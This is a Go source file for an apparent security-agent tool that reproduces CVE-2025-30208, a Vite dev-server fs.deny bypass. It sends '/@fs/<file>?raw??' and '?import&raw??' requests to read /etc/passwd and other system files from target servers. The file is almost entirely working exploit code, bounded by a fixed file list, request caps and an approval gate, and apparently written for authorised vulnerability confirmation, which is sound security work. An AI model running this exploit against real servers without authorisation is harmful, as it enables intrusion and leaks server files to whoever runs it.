package tools

// vite_fs_bypass — reproduksi CVE-2025-30208 (Vite dev server:
// `server.fs.deny` / allow-list bypass lewat `?raw??` → pembacaan file
// arbitrer) pada URL milik user.
//
// EKSPLOITASI NATIVE, BOUNDED (DESIGN/SECURITY.md §8):
//   - RiskLevel=high → gate manifest M-A (persetujuan user per task).
//   - Serangan ini TIDAK punya payload: hanya query suffix TETAP
//     (`?raw??`, `?import&raw??`) pada URL `@fs`. TIDAK ADA perintah,
//     file, atau kredensial yang direlay model.
//   - Daftar file DIBANGUN tool: hanya file sistem well-known
//     (/etc/passwd, /etc/os-release, /etc/hosts, /etc/hostname). Model
//     hanya memilih target; tidak ada jalur memilih file arbitrer —
//     bukan relay file, dan bukan pembacaan `.env`/kunci rahasia.
//   - Konfirmasi diferensial berlapis per file:
//       1. baseline `/@fs/<file>` tanpa query harus DIBLOKIR (403) —
//          membuktikan gate filesystem memang aktif;
//       2. bypass dengan satu suffix harus 200 dan isinya cocok dengan
//          signature file tersebut (bukan halaman error/HTML/SPA shell);
//       3. verifikasi memakai suffix KEDUA (sintaks berbeda, mekanisme
//          sama) dan baseline diulang — keduanya harus mereproduksi.
//     Bila baseline justru 200 berisi file, gate filesystem tidak ada:
//     dihitung `ungated` dan TIDAK diklaim sebagai CVE ini.
//   - Signature file sengaja KUAT (lihat viteFiles); halaman 403 Vite,
//     index.html SPA, dan body yang meng-echo URL tidak lolos.
//   - Versi Vite TIDAK diklaim (fingerprint tidak andal); yang
//     dilaporkan adalah perilaku teramati.
//   - Cap request keras per target; preview ≤ 500 karakter.
//
// Rentang rentan (GHSA-x574-m823-4x7w): >=6.2.0 <=6.2.2, >=6.1.0
// <=6.1.1, >=6.0.0 <=6.0.11, >=5.0.0 <=5.4.14, <=4.5.9. Fixed:
// 6.2.3 / 6.1.2 / 6.0.12 / 5.4.15 / 4.5.10.

import (
	"context"
	"fmt"
	"io"
	"net/http"
	"net/url"
	"path/filepath"
	"strings"
	"time"

	"agent1337/internal/registry"
)

const (
	// viteMaxReqPerTarget: anggaran request per target. Biaya pass penuh
	// yang DIJAMIN muat (TestViteCapCoversFullPass menjaga sinkron):
	//
	//	4 file × (baseline + suffix1 + suffix2)        = 12
	//	verifikasi: suffix kedua + baseline ulang      = 2
	//	-----------------------------------------------------
	//	total                                          = 14
	//
	// Cap 20 menyisakan ruang kepala. Sapuan berhenti pada hit pertama;
	// urutan tetap (slice) → deterministik.
	viteMaxReqPerTarget = 20

	vitePreviewLen = 500

	// viteDenyMarker: penanda halaman penolakan Vite. Body yang memuat
	// penanda ini tidak pernah dianggap sebagai isi file.
	viteDenyMarker = "outside of Vite serving allow list"

	// viteMaxContentBytes: isi file yang disimpan/dikutip dipotong.
	viteMaxContentBytes = 8192
)

// viteFile satu file well-known yang boleh dibaca tool. Urutan tetap
// (determinisme). Signature sengaja KUAT: halaman error/HTML/JSON tidak
// boleh lolos.
type viteFile struct {
	path  string // path absolut di server
	label string
	sig   func(string) bool
}

var viteFiles = []viteFile{
	{path: "/etc/passwd", label: "passwd", sig: func(s string) bool {
		return strings.Contains(s, "root:") && strings.Contains(s, ":0:0:")
	}},
	{path: "/etc/os-release", label: "os-release", sig: func(s string) bool {
		return strings.Contains(s, "PRETTY_NAME=") ||
			(strings.Contains(s, "ID=") && strings.Contains(s, "VERSION"))
	}},
	{path: "/etc/hosts", label: "hosts", sig: func(s string) bool {
		return strings.Contains(s, "localhost") &&
			(strings.Contains(s, "127.0.0.1") || strings.Contains(s, "::1"))
	}},
	{path: "/etc/hostname", label: "hostname", sig: func(s string) bool {
		// hostname: SATU token RFC1123-ish — spasi/tag/HTML menandakan
		// bukan hostname ("not found" ditolak di sini). Token polos saja
		// tidak cukup: "Forbidden"/"forbidden"/"error" juga token polos,
		// jadi bentuknya harus khas hostname — FQDN ber-titik, atau
		// hostname kontainer (hex, mis. 12 karakter ID docker).
		t := strings.TrimSpace(s)
		if t == "" || len(t) > 253 || strings.ContainsAny(t, " \t<>:;'\"=") {
			return false
		}
		for i := 0; i < len(t); i++ {
			c := t[i]
			ok := c >= 'a' && c <= 'z' || c >= 'A' && c <= 'Z' || c >= '0' && c <= '9' || c == '.' || c == '-'
			if !ok {
				return false
			}
		}
		if strings.Contains(t, ".") {
			return true
		}
		if len(t) < 6 {
			return false
		}
		for i := 0; i < len(t); i++ {
			c := t[i]
			if !(c >= '0' && c <= '9' || c >= 'a' && c <= 'f') {
				return false
			}
		}
		return true
	}},
}

// viteBypassSuffixes: korpus query TETAP. Keduanya didokumentasikan di
// advisory; urutan tetap → deterministik. Sintaks berbeda supaya
// verifikasi memakai jalur yang tidak identik dengan percobaan pertama.
var viteBypassSuffixes = []string{"?raw??", "?import&raw??"}

// viteProbe satu respons GET yang sudah dipotong.
type viteProbe struct {
	status int
	body   string
	length int
}

// viteGet GET dengan anggaran request. Redirect TIDAK diikuti: 403 adalah
// sinyal gate, dan tool tidak boleh "mengikuti" server ke alamat lain.
func viteGet(ctx context.Context, c *vulnClient, rawurl string, used *int, cap int) (viteProbe, error) {
	if *used >= cap {
		return viteProbe{}, errExploitBudget
	}
	*used++
	req, err := http.NewRequestWithContext(ctx, http.MethodGet, rawurl, nil)
	if err != nil {
		return viteProbe{}, err
	}
	ua := c.ua
	if ua == "" {
		ua = exploitUA
	}
	req.Header.Set("User-Agent", ua)
	resp, err := c.h.Do(req)
	if err != nil {
		return viteProbe{}, err
	}
	defer resp.Body.Close()
	body, _ := io.ReadAll(io.LimitReader(resp.Body, exploitMaxBody))
	return viteProbe{status: resp.StatusCode, body: string(body), length: len(body)}, nil
}

// viteOrigin: skema+host dari target. `@fs` selalu relatif ke root dev
// server, jadi path target diabaikan (didokumentasikan di Description).
func viteOrigin(rawurl string) (string, error) {
	u, err := url.Parse(rawurl)
	if err != nil || u.Host == "" {
		return "", fmt.Errorf("URL tidak valid")
	}
	scheme := strings.ToLower(u.Scheme)
	if scheme != "http" && scheme != "https" {
		return "", fmt.Errorf("skema harus http atau https")
	}
	return scheme + "://" + u.Host, nil
}

// viteRawContent mengekstrak isi file dari respons modul Vite.
//
//	`?raw` / `?import&raw` mengembalikan `export default "<escaped>"`.
//
// Escape JS yang lazim di-unescape (\\n, \\r, \\t, \\", \\\\, \\uXXXX) supaya
// signature file (yang ditulis dengan baris baru asli) tetap cocok.
// Bila pembungkus tidak ada, body dipakai apa adanya HANYA bila bukan
// HTML — halaman error/SPA shell tidak boleh lolos sebagai isi file.
func viteRawContent(body string) (string, bool) {
	const marker = "export default "
	i := strings.Index(body, marker)
	if i < 0 {
		low := strings.ToLower(body)
		if strings.Contains(low, "<html") || strings.Contains(low, "<!doctype") ||
			strings.Contains(low, "<body") || strings.Contains(body, viteDenyMarker) {
			return "", false
		}
		return body, true
	}
	rest := body[i+len(marker):]
	if rest == "" {
		return "", false
	}
	q := rest[0]
	if q != '"' && q != '\'' {
		return "", false
	}
	var b strings.Builder
	for j := 1; j < len(rest); j++ {
		ch := rest[j]
		if ch == '\\' && j+1 < len(rest) {
			j++
			switch rest[j] {
			case 'n':
				b.WriteByte('\n')
			case 'r':
				b.WriteByte('\r')
			case 't':
				b.WriteByte('\t')
			case '"', '\'', '\\', '/':
				b.WriteByte(rest[j])
			case 'u':
				if j+4 < len(rest) && isHex4(rest[j+1:j+5]) {
					b.WriteRune(rune(hex4(rest[j+1 : j+5])))
					j += 4
				} else {
					b.WriteByte('u')
				}
			default:
				b.WriteByte(rest[j])
			}
			continue
		}
		if ch == q {
			return b.String(), true
		}
		b.WriteByte(ch)
	}
	return "", false // string tidak ditutup
}

func isHex4(s string) bool {
	if len(s) != 4 {
		return false
	}
	for i := 0; i < 4; i++ {
		c := s[i]
		ok := c >= '0' && c <= '9' || c >= 'a' && c <= 'f' || c >= 'A' && c <= 'F'
		if !ok {
			return false
		}
	}
	return true
}

func hex4(s string) int {
	v := 0
	for i := 0; i < 4; i++ {
		c := s[i]
		v <<= 4
		switch {
		case c >= '0' && c <= '9':
			v |= int(c - '0')
		case c >= 'a' && c <= 'f':
			v |= int(c-'a') + 10
		case c >= 'A' && c <= 'F':
			v |= int(c-'A') + 10
		}
	}
	return v
}

// viteDenied: status yang menandakan gate filesystem aktif. 403 adalah
// sinyal resmi Vite; 404 diterima sebagai "tidak dapat dibedakan" dan
// membuat file di-skip (bukan bukti gate).
func viteDenied(status int) bool { return status == http.StatusForbidden }

// viteFileContent: body → isi file yang lolos signature. Satu gerbang
// untuk semua jalur supaya definisi FP satu sumber.
func viteFileContent(body string, f viteFile) (string, bool) {
	if strings.Contains(body, viteDenyMarker) {
		return "", false
	}
	content, ok := viteRawContent(body)
	if !ok {
		return "", false
	}
	if len(content) > viteMaxContentBytes {
		content = content[:viteMaxContentBytes]
	}
	if !f.sig(content) {
		return "", false
	}
	return content, true
}

// viteLooksLikeVite: indikator ringan bahwa target memang dev server
// Vite (halaman penolakan khas). Hanya untuk pelaporan.
func viteLooksLikeVite(p viteProbe) bool {
	return strings.Contains(p.body, viteDenyMarker) ||
		strings.Contains(p.body, "403 Restricted")
}

// vitePreview membersihkan kutipan isi file untuk laporan.
func vitePreview(content string) string {
	return exploitPrintable(strings.TrimSpace(content), vitePreviewLen)
}

// ViteFSBypass membuat tool `vite_fs_bypass`.
func ViteFSBypass() *registry.Tool {
	return &registry.Tool{
		Name:        "vite_fs_bypass",
		Version:     "1.0.0",
		Category:    "web",
		Kind:        registry.KindScanner,
		RiskLevel:   registry.RiskHigh,
		InputKind:   registry.InputNetwork,
		MitreID:     "T1190",
		MitreName:   "Exploit Public-Facing Application",
		ChainStates: []string{"confirmed", "file_read"},
		MaxTargets:  exploitMaxTargets,
		Description: "Reproduce CVE-2025-30208 (Vite dev server server.fs.deny / allow-list bypass) on user-approved sites: appending a fixed query suffix (?raw?? or ?import&raw??) to an @fs URL makes affected Vite versions (6.2.0-6.2.2, 6.1.0-6.1.1, 6.0.0-6.0.11, 5.0.0-5.4.14, <=4.5.9) return the contents of files outside the serving allow list. The tool reads only a fixed corpus of well-known system files (/etc/passwd, /etc/os-release, /etc/hosts, /etc/hostname) — there is no payload, no command, no credential, and no way for the model to name a file; it chooses only the target. Confirmation is differential: the plain @fs URL must be blocked with 403, the bypass must return 200 content matching that file's signature, and a second suffix syntax plus a repeated baseline must reproduce it. A server whose plain @fs URL already returns the file is reported as ungated, never as this CVE. Version is not claimed. Requires user approval.",
		Params: []registry.Param{
			{Name: "targets", Type: registry.ParamURL, Required: true,
				Description: "Vite dev server URL(s), http(s)://host[:port] (user-defined targets only); any path component is ignored because @fs is root-relative; may reference a previous task with task:<task_id>"},
			{Name: "timeout_ms", Type: registry.ParamInt, Default: int64(10000), Min: i64(500), Max: i64(30000),
				Description: "Per-request timeout in milliseconds"},
		},
		Run: runViteFSBypass,
	}
}

// viteResult satu baris artifact vite_fs_bypass.jsonl.
type viteResult struct {
	Target         string `json:"target"`
	State          string `json:"state,omitempty"` // confirmed | none
	File           string `json:"file,omitempty"`
	Suffix         string `json:"suffix,omitempty"`
	BaselineStatus int    `json:"baseline_status,omitempty"`
	BypassStatus   int    `json:"bypass_status,omitempty"`
	VerifyStatus   int    `json:"verify_status,omitempty"`
	Preview        string `json:"preview,omitempty"`
	Requests       int    `json:"requests"`
	Note           string `json:"note,omitempty"`
}

type viteOutcome struct {
	result   viteResult
	rows     []registry.Row
	counters map[string]int64
}

func runViteFSBypass(ctx context.Context, in registry.Input, ev registry.Emitter) (registry.Output, error) {
	urls, err := exploitTargets(in.Params, ev)
	if err != nil {
		return registry.Output{}, err
	}
	if len(urls) == 0 {
		return registry.Output{}, fmt.Errorf("targets kosong")
	}

	timeoutMs := intParam(in.Params, "timeout_ms", 10000)
	if timeoutMs < 500 {
		timeoutMs = 500
	}
	if timeoutMs > 30000 {
		timeoutMs = 30000
	}

	client := newExploitClient()
	client.h.Timeout = time.Duration(timeoutMs) * time.Millisecond

	counters := map[string]int64{}
	var results []viteResult
	var samples []string
	for i, target := range urls {
		if err := ctx.Err(); err != nil {
			return registry.Output{}, fmt.Errorf("dibatalkan")
		}
		ev.Progress(int64(i), int64(len(urls)))
		oc := viteOne(ctx, client, target)
		for k, v := range oc.counters {
			counters[k] += v
			ev.Counter(k, v)
		}
		for _, r := range oc.rows {
			ev.Row(r)
		}
		results = append(results, oc.result)
		if oc.result.State == "confirmed" && len(samples) < 20 {
			samples = append(samples, fmt.Sprintf("confirmed bypass fs.deny Vite @ %s (%s, baseline 403 → bypass 200)",
				oc.result.Target, oc.result.File))
		}
	}
	ev.Progress(1, 1)

	if len(samples) == 0 {
		samples = append(samples, "tidak ada bypass fs.deny Vite yang terkonfirmasi")
	}

	notes := []string{
		"Eksploitasi BOUNDED: query suffix TETAP (?raw?? / ?import&raw??) pada URL @fs — tidak ada payload, perintah, file, atau kredensial",
		"korpus file TETAP (well-known system files); model hanya memilih target, tidak pernah memilih file",
		fmt.Sprintf("konfirmasi diferensial: baseline @fs harus 403, bypass harus 200 + signature file, verifikasi memakai suffix kedua + baseline ulang; cap keras %d request/target, %d target", viteMaxReqPerTarget, exploitMaxTargets),
		"baseline yang sudah 200 berisi file berarti gate filesystem tidak ada — dilaporkan ungated, bukan CVE-2025-30208",
		"tool tidak mengubah state target dan tidak membaca file aplikasi/rahasia (.env, kunci, dsb.)",
		"versi Vite tidak diklaim — rentang rentan 6.2.0-6.2.2, 6.1.0-6.1.1, 6.0.0-6.0.11, 5.0.0-5.4.14, <=4.5.9; fixed 6.2.3 / 6.1.2 / 6.0.12 / 5.4.15 / 4.5.10",
	}

	var artifacts []registry.ArtifactRef
	if in.Workdir != "" {
		path := filepath.Join(in.Workdir, "vite_fs_bypass.jsonl")
		if err := writeJSONL(path, results); err != nil {
			ev.Log("warn", "gagal menulis vite_fs_bypass.jsonl: "+err.Error())
		} else {
			artifacts = append(artifacts, exploitArtifactRef(in.Workdir, "vite_fs_bypass.jsonl", len(results)))
		}
	}

	return registry.Output{
		Summary: registry.SummarySpec{
			Tool: "vite_fs_bypass", Status: "ok",
			Counters: counters,
			Samples:  samples,
			Notes:    notes,
		},
		Artifacts: artifacts,
	}, nil
}

// viteOne memproses satu target: sapuan korpus file (baseline → suffix 1
// → suffix 2) lalu verifikasi. Deterministik: urutan file dan suffix
// tetap.
func viteOne(ctx context.Context, c *vulnClient, target string) viteOutcome {
	oc := viteOutcome{counters: map[string]int64{}}
	oc.result = viteResult{Target: target}
	used := 0
	finish := func() viteOutcome {
		oc.result.Requests = used
		return oc
	}
	fail := func(msg string) viteOutcome {
		oc.result.State = "none"
		oc.result.Note = msg
		oc.counters["errors"]++
		oc.rows = append(oc.rows, registry.Row{Target: target, State: "error", Detail: sanitizeDetail(msg)})
		return finish()
	}
	note := func(msg string) {
		if oc.result.Note == "" {
			oc.result.Note = msg
		} else {
			oc.result.Note += "; " + msg
		}
	}

	origin, err := viteOrigin(target)
	if err != nil {
		return fail("URL target tidak valid: " + err.Error())
	}

	nextSeen := false
	for _, f := range viteFiles {
		if ctx.Err() != nil {
			break
		}
		if used >= viteMaxReqPerTarget {
			note("anggaran request habis sebelum sapuan selesai — cakupan terbatas")
			break
		}
		u := origin + "/@fs" + f.path

		baseline, berr := viteGet(ctx, c, u, &used, viteMaxReqPerTarget)
		if berr != nil {
			if berr == errExploitBudget {
				break
			}
			continue // file ini tidak bisa dinilai; lanjut
		}
		if viteLooksLikeVite(baseline) {
			nextSeen = true
		}

		switch {
		case viteDenied(baseline.status):
			oc.counters["protected_paths"]++
		case baseline.status == http.StatusOK:
			if _, ok := viteFileContent(baseline.body, f); ok {
				// Gate filesystem tidak ada sama sekali: bukan CVE ini.
				oc.counters["ungated"]++
				note(fmt.Sprintf("%s sudah terbaca tanpa suffix — @fs tidak dibatasi, mekanisme berbeda", f.path))
				continue
			}
			continue // 200 tapi bukan isi file (SPA shell/HTML)
		default:
			continue // 404/5xx: tidak bisa dibedakan
		}

		for ti, suffix := range viteBypassSuffixes {
			if used >= viteMaxReqPerTarget {
				break
			}
			bypass, yerr := viteGet(ctx, c, u+suffix, &used, viteMaxReqPerTarget)
			if yerr != nil {
				if yerr == errExploitBudget {
					break
				}
				continue
			}
			if viteLooksLikeVite(bypass) {
				nextSeen = true
			}
			content, ok := viteFileContent(bypass.body, f)
			if bypass.status != http.StatusOK || !ok {
				continue
			}

			// Verifikasi: suffix KEDUA (sintaks berbeda) harus juga
			// membaca file yang sama, dan baseline harus tetap tertutup.
			other := viteBypassSuffixes[(ti+1)%len(viteBypassSuffixes)]
			verify, verr := viteGet(ctx, c, u+other, &used, viteMaxReqPerTarget)
			if verr != nil {
				if verr == errExploitBudget {
					break
				}
				continue
			}
			rebase, rerr := viteGet(ctx, c, u, &used, viteMaxReqPerTarget)
			if rerr != nil {
				if rerr == errExploitBudget {
					break
				}
				continue
			}
			_, vok := viteFileContent(verify.body, f)
			if verify.status != http.StatusOK || !vok || !viteDenied(rebase.status) {
				oc.counters["unverified_hits"]++
				note("hit bypass tidak tereproduksi pada verifikasi — tidak dilaporkan")
				continue
			}

			oc.result.State = "confirmed"
			oc.result.File = f.path
			oc.result.Suffix = suffix
			oc.result.BaselineStatus = baseline.status
			oc.result.BypassStatus = bypass.status
			oc.result.VerifyStatus = verify.status
			oc.result.Preview = vitePreview(content)
			oc.counters["confirmed"]++
			oc.counters["file_read"]++
			oc.rows = append(oc.rows, registry.Row{
				Target: target, State: "confirmed",
				Detail: sanitizeDetail(fmt.Sprintf("Vite: %s terbaca melewati gate filesystem (baseline 403, bypass 200, verifikasi %s 200)",
					f.path, other)),
				Extra: extraJSON(map[string]any{
					"file":            f.path,
					"suffix":          suffix,
					"verify_suffix":   other,
					"baseline_status": baseline.status,
					"bypass_status":   bypass.status,
					"verify_status":   verify.status,
				}),
			})
			oc.rows = append(oc.rows, registry.Row{
				Target: target, State: "file_read",
				Detail: sanitizeDetail(fmt.Sprintf("%s: %s", f.path, oc.result.Preview)),
				Extra:  extraJSON(map[string]any{"file": f.path, "label": f.label, "preview": oc.result.Preview}),
			})
			if nextSeen {
				oc.counters["vite_detected"]++
			}
			return finish()
		}
	}

	if oc.result.State == "" {
		oc.result.State = "none"
		if nextSeen {
			oc.counters["vite_detected"]++
		}
		switch {
		case oc.counters["ungated"] > 0:
			// pesan sudah ditambahkan di loop
		case oc.counters["protected_paths"] == 0:
			note("tidak ada file yang tampak diblokir @fs — bukan dev server Vite yang rentan, atau file tidak ada")
		case oc.result.Note == "":
			note("gate filesystem tetap menolak dengan suffix bypass — target tampak sudah dipatch (>= 6.2.3/6.1.2/6.0.12/5.4.15/4.5.10)")
		}
	}
	return finish()
}
